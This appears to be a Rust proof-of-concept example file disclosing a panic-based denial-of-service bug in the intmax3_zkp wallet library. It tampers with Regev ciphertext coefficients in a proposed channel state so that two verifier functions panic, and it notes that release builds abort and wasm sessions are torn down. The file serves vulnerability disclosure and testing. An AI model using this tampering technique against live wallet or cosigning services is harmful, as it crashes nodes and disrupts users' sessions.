//! Standalone PoC for `state-update-verifier-linkage-before-validate-panic`.
//!
//! Uses only unmodified public `intmax3_zkp` APIs and programmatically generated fixtures.
//! Run in the default debug (`unwind`) profile so `catch_unwind` can observe the panic string
//! and exit with status 0:
//!
//! ```text
//! cargo run --offline --example state-update-verifier-linkage-before-validate-panic
//! ```
//!
//! In release builds (`[profile.release]` sets `panic = "abort"` in `Cargo.toml:337`), the
//! exact same call site aborts the process with `SIGABRT`; on `wasm32` (`wallet_cosign`), it
//! raises an `unreachable` trap that tears down the active session until reload.

use std::panic::{AssertUnwindSafe, catch_unwind};

use intmax3_zkp::{
    common::channel::{ChannelRecord, ChannelState, token_register_next_state},
    ethereum_types::{address::Address, bytes32::Bytes32, u32limb_trait::U32LimbTrait},
    regev::{REGEV_Q, RegevCiphertext, RegevSecurityLevel, encrypt_amount},
    wallet_core::{
        BuiltSend, ChannelSnapshot, MemberInfo, MemberKeys, SendPayload, add_signature,
        assemble_genesis_state, build_record, build_send_token_decrypted,
        default_settled_tx_accumulator, sign_state, verify_send_transition,
        verify_token_register_state_transition,
    },
};
use rand010::{SeedableRng as _, rngs::StdRng};

const LEVEL: RegevSecurityLevel = RegevSecurityLevel::Test;

fn member_info(slot: u32, keys: &MemberKeys) -> MemberInfo {
    MemberInfo {
        slot,
        pk_g: keys.pk_g(),
        pk_b: keys.pk_b(),
        regev_pk: keys.regev_pk.clone(),
    }
}

fn test_recipients(n: usize) -> Vec<Address> {
    (0..n)
        .map(|i| Address::from_u32_slice(&[0x7E57_0000u32.wrapping_add(i as u32); 5]).unwrap())
        .collect()
}

/// Build a 2-member + 1-delegate channel (delegate in slot 2) with real keys, a genesis with a
/// balance for every active slot, and both co-signing members' real Falcon signatures.
fn setup_delegate_channel(
    rng: &mut StdRng,
    channel_id: u32,
    balances: [u64; 3],
) -> (ChannelRecord, Vec<MemberKeys>, Vec<MemberInfo>, ChannelState) {
    let keys: Vec<MemberKeys> = (0..3).map(|_| MemberKeys::generate(rng)).collect();
    let members: Vec<MemberInfo> = keys
        .iter()
        .enumerate()
        .map(|(i, k)| member_info(i as u32, k))
        .collect();
    let record = build_record(channel_id, &members, 0, 1).expect("build delegate record");

    let mut cts: Vec<RegevCiphertext> = Vec::with_capacity(balances.len());
    let mut fund = 0u64;
    for (i, &bal) in balances.iter().enumerate() {
        let (ct, _w) = encrypt_amount(rng, &keys[i].regev_pk, bal).expect("encrypt genesis");
        cts.push(ct);
        fund += bal;
    }
    let pkds: Vec<Bytes32> = keys
        .iter()
        .map(|k| Bytes32::from(k.regev_pk.poseidon_digest()))
        .collect();
    let mut genesis =
        assemble_genesis_state(&record, &cts, &pkds, &test_recipients(cts.len()), fund)
            .expect("assemble genesis state");

    let g0 = sign_state(&keys[0], 0, &genesis).expect("member 0 sign genesis");
    add_signature(&mut genesis, g0);
    let g1 = sign_state(&keys[1], 1, &genesis).expect("member 1 sign genesis");
    add_signature(&mut genesis, g1);

    (record, keys, members, genesis)
}

fn extract_panic_message(payload: Box<dyn std::any::Any + Send>) -> String {
    payload
        .downcast_ref::<&str>()
        .map(|s| (*s).to_string())
        .or_else(|| payload.downcast_ref::<String>().cloned())
        .unwrap_or_else(|| "<non-string panic payload>".to_string())
}

fn poc_linkage_panics_on_noncanonical_proposed_next_state_ct() {
    let mut rng = StdRng::seed_from_u64(0xC0_4C);
    let (record, keys, members, genesis) = setup_delegate_channel(&mut rng, 11, [50, 30, 20]);
    let snapshot = ChannelSnapshot {
        record: record.clone(),
        state: genesis,
        members,
        settled_tx_accumulator: default_settled_tx_accumulator(),
    };
    let BuiltSend { mut payload, .. } = build_send_token_decrypted(
        &keys[0],
        &snapshot,
        0,
        1,
        0,
        5,
        Bytes32::default(),
        LEVEL,
        &mut rng,
    )
    .expect("build_send_token_decrypted");

    // Control: the unmodified, validly A11-signed payload verifies cleanly.
    verify_send_transition(&snapshot.state, &record, &payload, LEVEL, None, None)
        .expect("honest payload must verify");
    println!("CONTROL: honest SendPayload verified");

    // Attack: keep channel_tx and its A11 signature untouched; corrupt one coefficient of a
    // non-zero ciphertext in proposed_next_state (which is not covered by the IMPA signature).
    payload.proposed_next_state.balance_state.enc_balances[1][0].c1[0] = REGEV_Q;

    // Round-trip through JSON to mirror wire deserialization.
    let wire = serde_json::to_string(&payload).expect("serialize tampered payload");
    let payload: SendPayload =
        serde_json::from_str(&wire).expect("serde accepts non-canonical RegevCiphertext");

    let outcome = catch_unwind(AssertUnwindSafe(|| {
        verify_send_transition(&snapshot.state, &record, &payload, LEVEL, None, None)
    }));
    match outcome {
        Ok(Err(e)) => panic!("NOT VULNERABLE: verify_send_transition returned error: {e}"),
        Ok(Ok(())) => panic!("NOT VULNERABLE: verify_send_transition accepted tampered payload"),
        Err(p) => {
            let msg = extract_panic_message(p);
            println!("POC: verify_send_transition PANICKED: {msg}");
            assert!(
                msg.contains("digest() on an invalid RegevCiphertext"),
                "unexpected panic message: {msg}"
            );
        }
    }
}

fn poc_token_register_gate_panics_on_noncanonical_proposed_ct() {
    let mut rng = StdRng::seed_from_u64(0xC0_4D);
    let (record, _keys, _members, genesis) = setup_delegate_channel(&mut rng, 11, [50, 30, 20]);
    let mut proposed = token_register_next_state(&genesis, 7).expect("canonical token register");

    // Control: the unmodified proposal verifies cleanly.
    verify_token_register_state_transition(&genesis, &record, &proposed, 7)
        .expect("honest token-register proposal must verify");
    println!("CONTROL: honest TokenRegister proposal verified");

    // Attack: empty c2 in a proposed balance ciphertext (no signature required at all).
    proposed.balance_state.enc_balances[0][0].c2 = Vec::new();
    let outcome = catch_unwind(AssertUnwindSafe(|| {
        verify_token_register_state_transition(&genesis, &record, &proposed, 7)
    }));
    match outcome {
        Ok(r) => {
            panic!("NOT VULNERABLE: verify_token_register_state_transition returned {r:?}")
        }
        Err(p) => {
            let msg = extract_panic_message(p);
            println!("POC: verify_token_register_state_transition PANICKED: {msg}");
            assert!(
                msg.contains("digest() on an invalid RegevCiphertext"),
                "unexpected panic message: {msg}"
            );
        }
    }
}

fn main() {
    poc_linkage_panics_on_noncanonical_proposed_next_state_ct();
    poc_token_register_gate_panics_on_noncanonical_proposed_ct();
    println!("OK: both unvalidated-next_state linkage panics reproduced cleanly");
}
